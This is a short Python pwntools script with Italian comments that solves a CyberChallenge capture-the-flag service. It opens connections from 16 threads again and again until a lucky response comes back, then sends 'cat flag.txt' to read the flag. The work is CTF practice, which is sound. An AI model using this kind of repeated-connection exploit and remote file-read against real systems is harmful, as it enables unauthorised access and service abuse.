from pwn import *
import concurrent.futures
import threading
import os

# Creiamo un "semaforo" globale. Quando un thread trova la flag, lo accende.
stop_event = threading.Event()

def solve():
    # Se un altro thread ha già trovato la soluzione, esco subito
    if stop_event.is_set():
        return False

    HOST = "luck.challs.cyberchallenge.it"
    PORT = 9133
    
    try:
        # Disabilitiamo i log specifici per questa connessione per evitare spam
        io = remote(HOST, PORT)
        io.sendlineafter(b"Hi, what's your name? ", b"PLS")
        
        io.recvline()
        io.recvline()
        
        line = io.recvline(timeout=7)
        
        if b"Nope! Sorry" in line:
            io.close()
            return False
        else:
            # DAJE ROMA
            print("\n[+] Trovato qualcosa di interessante!\n")
            
            io.sendline(b"cat flag.txt")
            line = io.recvline(timeout=3)

            if line and b"Nope! Sorry" not in line:
                print(f"\n[FLAG TROVATA] {line.decode().strip()}\n")
                
                # Segnalo a tutti gli altri thread di fermarsi
                stop_event.set()
                
                os._exit(0) 
            else:
                return False
            
            io.close()
            return True
            
    except Exception:
        if 'io' in locals():
            io.close()
        return False

# Disabilito i log globali
context.log_level = 'error'


MAX_THREADS = 16

print("DAJE")

with concurrent.futures.ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
    while not stop_event.is_set():
        executor.submit(solve)
        
        time.sleep(0.05)